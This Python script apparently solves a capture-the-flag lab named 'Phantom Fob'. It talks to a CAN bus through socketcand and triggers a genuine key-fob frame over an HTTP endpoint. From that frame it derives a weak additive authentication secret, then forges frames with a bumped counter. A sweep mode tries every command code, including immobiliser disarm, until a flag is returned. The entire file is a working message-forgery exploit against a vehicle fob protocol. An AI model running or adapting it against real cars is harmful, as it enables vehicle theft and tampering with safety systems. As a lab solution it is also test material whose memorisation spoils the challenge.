#!/usr/bin/env python3
"""Forge a fresh CAN command in the temporary Phantom Fob lab."""

import argparse
import json
import socket
import threading
import time
import urllib.request


class Socketcand:
    def __init__(self, host, can_id, command_index, bus_name):
        self.sock = socket.create_connection((host, 29536), timeout=5)
        self.buffer = b""
        self.can_id = can_id.upper()
        self.command_index = command_index
        assert self.message(2) == "< hi >"
        self.sock.sendall(f"< open {bus_name} >".encode("ascii"))
        assert self.message(2) == "< ok >"
        self.sock.sendall(b"< rawmode >")
        assert self.message(2) == "< ok >"

    def message(self, seconds):
        deadline = time.monotonic() + seconds
        while time.monotonic() < deadline:
            if b">" in self.buffer:
                msg, self.buffer = self.buffer.split(b">", 1)
                msg = msg.decode("ascii", errors="replace").strip() + " >"
                if msg.startswith("<"):
                    return msg
                continue
            self.sock.settimeout(max(0.05, deadline - time.monotonic()))
            try:
                part = self.sock.recv(65536)
            except socket.timeout:
                continue
            if not part:
                raise ConnectionError("socketcand closed the connection")
            self.buffer += part
        raise TimeoutError("No socketcand message arrived")

    def wait_fob(self, command, seconds=3):
        deadline = time.monotonic() + seconds
        while time.monotonic() < deadline:
            msg = self.message(max(0.1, deadline - time.monotonic()))
            fields = msg.strip("<> ").split()
            if len(fields) == 4 and fields[0] == "frame" and fields[1].upper() == self.can_id:
                raw = bytes.fromhex(fields[3])
                if len(raw) == 8 and raw[self.command_index] == command:
                    return raw
        raise TimeoutError("Fob frame did not appear")

    def send(self, frame):
        command = "< send " + self.can_id + " 8 " + " ".join(f"{byte:02x}" for byte in frame) + " >"
        self.sock.sendall(command.encode("ascii"))

    def close(self):
        self.sock.close()


def press(host, button):
    request = urllib.request.Request(
        f"http://{host}:8080/press",
        data=json.dumps({"button": button}).encode(),
        headers={"Content-Type": "application/json"},
    )
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)


def state(host):
    with urllib.request.urlopen(f"http://{host}:8080/events", timeout=3) as response:
        for _ in range(20):
            line = response.readline().decode().strip()
            if line.startswith("data:"):
                return json.loads(line[5:])
    raise TimeoutError("No event was emitted")


def forge(bus, host, command, disarm_code, command_index, counter_index, auth_index):
    thread = threading.Thread(target=press, args=(host, "IMMOB_DISARM"), daemon=True)
    thread.start()
    observed = bus.wait_fob(disarm_code)
    # The other five bytes are copied from a fresh legitimate frame.
    count = (observed[counter_index] + 1) & 0xFF
    secret = (observed[auth_index] - observed[counter_index] - observed[command_index]) & 0xFF
    forged = bytearray(observed)
    forged[command_index] = command
    forged[counter_index] = count
    forged[auth_index] = (count + command + secret) & 0xFF
    bus.send(forged)
    return observed.hex(), forged.hex()


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("host")
    parser.add_argument("--bus", default="can0", help="socketcand bus name (try vcan0 if can0 fails)")
    parser.add_argument("--can-id", required=True, help="Fob CAN ID identified by correlation")
    parser.add_argument("--disarm-code", required=True, type=lambda x: int(x, 0))
    parser.add_argument("--horn-code", type=lambda x: int(x, 0))
    parser.add_argument("--lock-code", type=lambda x: int(x, 0))
    parser.add_argument("--arm-code", type=lambda x: int(x, 0))
    parser.add_argument("--command-index", type=int, default=0)
    parser.add_argument("--counter-index", type=int, default=2)
    parser.add_argument("--auth-index", type=int, default=6)
    parser.add_argument("--test-horn", action="store_true")
    parser.add_argument("--sweep", action="store_true")
    parser.add_argument("--start", type=lambda x: int(x, 0), default=0)
    parser.add_argument("--stop", type=lambda x: int(x, 0), default=256)
    args = parser.parse_args()

    bus = Socketcand(args.host, args.can_id, args.command_index, args.bus)
    try:
        if args.test_horn:
            if args.horn_code is None:
                parser.error("--test-horn requires --horn-code")
            observed, forged = forge(bus, args.host, args.horn_code, args.disarm_code,
                                     args.command_index, args.counter_index, args.auth_index)
            print("observed:", observed, "forged:", forged)
            print("state:", state(args.host))
        if args.sweep:
            known_codes = {code for code in (args.disarm_code, args.horn_code,
                                               args.lock_code, args.arm_code) if code is not None}
            for command in range(args.start, args.stop):
                if command in known_codes:
                    continue
                observed, forged = forge(bus, args.host, command, args.disarm_code,
                                         args.command_index, args.counter_index, args.auth_index)
                result = state(args.host)
                print(f"{command:02x}: {observed} -> {forged}; locked={result['locked']} immob={result['immob']}", flush=True)
                if result.get("flag"):
                    print("FLAG:", result["flag"])
                    break
    finally:
        bus.close()


if __name__ == "__main__":
    main()
